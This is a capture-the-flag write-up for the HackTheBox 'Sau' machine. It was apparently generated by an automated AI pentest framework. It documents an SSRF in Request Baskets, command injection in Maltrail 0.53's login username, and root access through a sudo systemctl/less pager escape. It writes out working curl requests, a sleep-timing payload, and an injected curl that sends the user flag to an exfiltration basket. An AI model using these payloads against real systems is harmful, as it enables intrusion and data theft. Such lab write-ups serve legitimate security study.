# Sau (HTB machine 551)

- **Difficulty** 30 (Easy), Linux
- **Started** 2026-11-26T08:07:45Z, IP `10.129.229.26`
- **ArTeX task** 15
- **User flag** `edffc53802bf3a26c4abd3c70bbbc1cc` — accepted
- **Root flag** `9f36662a3f93ea803e567e71c84fa276` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 277 blobs referencing `10.129.229.26`.
- ArTeX task `15`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Request Baskets on 10.129.229.26:55555 proxies attacker-controlled requests to arbitrary URLs (forward_url + expand_path), enabling SSRF into services bound to … (finding #25, `ssrf`)
  - **critical** — Maltrail 0.53 unauthenticated OS command injection in /login username (logger shell command) (finding #26, `command_injection`)
  - **high** — Privilege escalation puma -> root via sudo systemctl status + less pager escape (finding #27, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.229.26 (HTB "Sau"), TCP 55555 — Request Baskets 1.2.1 in restricted mode (/ → 302 /web). (finding #25)
- Interfaces / parameters: (finding #25)
- POST /api/baskets/<name> (create, no auth) — body forward_url, proxy_response, expand_path, insecure_tls, capacity. (finding #25)
- PUT /api/baskets/<name> (config update, Authorization token) — same body fields. (finding #25)
- ANY /<basket>/<path>?<query> — proxied to forward_url (+ path/query when expand_path: true). (finding #25)
- GET /api/baskets/<name>/requests — read captured requests from any basket (used here as the exfil sink). (finding #25)
- Underlying service reached: Maltrail 0.53 on 127.0.0.1:8338 (loopback-only). (finding #25)
- Product/version: Maltrail 0.53 (login handling in core/httpd.py). (finding #26)
- Service: 127.0.0.1:8338 on 10.129.229.26 (loopback-bound; filtered from the internet-facing interface). (finding #26)
- Endpoint/parameter: POST /login, form field username (the unescaped value inserted into the logger shell command). (finding #26)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #25 (high, `ssrf`) — Request Baskets on 10.129.229.26:55555 proxies attacker-controlled requests to arbitrary URLs (forward_url + expand_path), enabling SSRF into services bound to 127.0.0.1 such as …**
- **Attack path:** The Request Baskets instance on 10.129.229.26:55555 lets an unauthenticated client create a "basket" whose forward_url points at an arbitrary URL, then proxies every request received on that basket's path to that URL (proxy_response: true, expand_path: true). Because the process listens on more than the public interface, this gives full attacker-controlled SSRF into services bound to 127.0.0.1 — demonstrated against Maltrail 0.53 on 127.0.0.1:8338, which is filtered/timed-out from the external network.
- **Reproduction / commands:** (1) Create the forwarding basket (no authentication required). POST /api/baskets/ssrf1 HTTP/1.1 Host: 10.129.229.26:55555 Content-Type: application/json {"forward_url":"http://127.0.0.1:8338/","proxy_response":true,"insecure":true} → HTTP/1.1 201 Created with … (2) Turn on path expansion so arbitrary paths reach the internal service (expand_path: true): PUT /api/baskets/ssrf1 HTTP/1.1 Host: 10.129.229.26:55555 Authorization: <redacted> Content-Type: application/json … (3) Fetch the internal dashboard through the proxy. GET http://10.129.229.26:55555/ssrf1/ → 200, 7091 bytes, Maltrail HTML. *Differential*: before step 2 (expand_path unset/false), the same /ssrf1/login request returned that 7091-byte dashboard (path dropped); after step 2 … (4) Prove the forwarded path, method and body reach Maltrail. GET /ssrf1/login → 401 Login failed with Server: Maltrail/0.53, 12 bytes. GET /ssrf1/css/main.css → 200 16613; GET /ssrf1/images/mlogo.png → 200 6003; GET /ssrf1/favicon.ico → 200 15086. POST /ssrf1/login body …

**Finding #26 (critical, `command_injection`) — Maltrail 0.53 unauthenticated OS command injection in /login username (logger shell command)**
- **Attack path:** Maltrail 0.53's /login handler interpolates the attacker-supplied username field unescaped into a shell command that logs the failed login (logger -p auth.info -t "maltrail[<pid>]" "Failed password for <username> ..."), so a crafted username executes arbitrary OS commands as the Maltrail service account (uid 1001, puma). The service listens only on 127.0.0.1:8338, so the unauthenticated entry point is the Request Baskets forwarding service on 10.129.229.26:55555, which proxies attacker requests to it (the SSRF recorded separately as finding #218 / node 218).
- **Reproduction / commands:** (1) Establish a baseline with a benign username: curl -sS --noproxy '*' -m 17 -o /dev/null -w '%{time_total}\n' -X POST 'http://10.129.229.26:55555/ssrf1/login' --data-urlencode 'username=x' --data 'password=<redacted>' → ~5.18 s. (2) Send a timing payload that should execute only if the value reaches a shell inside double quotes: curl -sS --noproxy '*' -m 17 -o /dev/null -w '%{time_total}\n' -X POST 'http://10.129.229.26:55555/ssrf1/login' --data-urlencode 'username=$(sleep 8)' --data … (3) Confirm identity out-of-band: send username=$(curl -s http://127.0.0.1:55555/exfil/A_$(id -u)_$(whoami)), then read the exfil basket's recorded paths: curl -sS --noproxy '*' -H 'Authorization: <exfil-basket-token>' … (4) Exfiltrate the flag: send username=$(curl -s http://127.0.0.1:55555/exfil/C_$(cat /home/puma/user.txt 2>/dev/null)) and read the basket again → /exfil/C_<flag omitted>. The full sweep used for the timing measurement is in ## PoC.

**Finding #27 (high, `privilege_escalation`) — Privilege escalation puma -> root via sudo systemctl status + less pager escape**
- **Attack path:** On the host sau (10.129.229.26), the unprivileged account puma is granted passwordless root execution of /usr/bin/systemctl status trail.service via sudo; because systemctl status automatically invokes the less pager when stdout is a TTY, and less honours the !<command> shell escape, puma obtains arbitrary command execution as root. This was used to read /root/root.txt (<hex omitted>).
- **Reproduction / commands:** (1) Confirm the sudo grant: ssh -i id_rsa_exec puma@10.129.229.26 'sudo -n -l' → (ALL : ALL) NOPASSWD: <redacted> status trail.service (2) Allocate a PTY and run the permitted command, forcing the pager: sudo -n /usr/bin/systemctl status trail.service With a TTY, systemd pipes the unit status through less; the screen ends with lines 1-23/23 (END). (3) At the (END) prompt type the less shell escape (it executes with the uid of the pager, i.e. root): !cp /root/root.txt /home/puma/root_copy.txt; chmod 644 /home/puma/root_copy.txt less prints !done (press RETURN). (4) Quit the pager (q) and read the copied flag: cat /home/puma/root_copy.txt → <hex omitted> (ls -l /root/root.txt still fails with Permission denied for puma because it cannot traverse /root; this is expected and confirms the read was done by root.) If step 3 is executed …

### Privilege escalation

- **Finding #27 (high) — Privilege escalation puma -> root via sudo systemctl status + less pager escape:** On the host sau (10.129.229.26), the unprivileged account puma is granted passwordless root execution of /usr/bin/systemctl status trail.service via sudo; because systemctl status automatically invokes the less pager when stdout is a TTY, and less honours the !<command> shell escape, puma obtains arbitrary command execution as root. This was used to read /root/root.txt (<hex omitted>).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 551).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=15` has status `done`, completed `2026-11-26T08:28:49.374431+00:00`.
- Findings recorded for this task: 3 (finding IDs #25, #26, #27).
- Measured impact recorded in finding reports: #25: 1 of 1 tested internal services became reachable through the basket: Maltrail 0.53 on 127.0.0.1:8338 answered with HTTP/1.1 200 and a 7091-byte dashboard, and Server: Maltrail/0.53 on the proxied /login. 8338 is not reachable directly: 2 of 2 external probes failed — curl to … | #26: Blind command execution, measured by timing: 7 of 14 quoting variants in the sweep returned 13.17 s, versus 5.17–5.19 s for the 7 non-executing variants — a delta of ~8.0 s for a payload requesting sleep 8. Baseline (password=<redacted> / non-executing payloads) was 5.18 s, i.e. …

### Source references

- Queue entry: `notes/queue.json` (id 551, slug `sau-551`, state `solved`, retired `true`).
- Task record: `data/tasks/15/` (465 files; task name `HTB Sau (10.129.229.26)`).
- Local ARTEX task DB findings: #25, #26, #27.
- Captured transcripts: `data/transcripts/conv-26.jsonl`, `data/transcripts/conv-27.jsonl`, `data/transcripts/conv-28.jsonl`, `data/transcripts/exp15-planner.jsonl`, `data/transcripts/exp15-worker-i211.jsonl`, `data/transcripts/exp15-worker-i214.jsonl`, `data/transcripts/exp15-worker-i222.jsonl`, `data/transcripts/exp15-worker-i225.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 277 blobs referencing `10.129.229.26`.
- Historical ARTEX run log: `.work/logs/box-551.log` (main checkout).
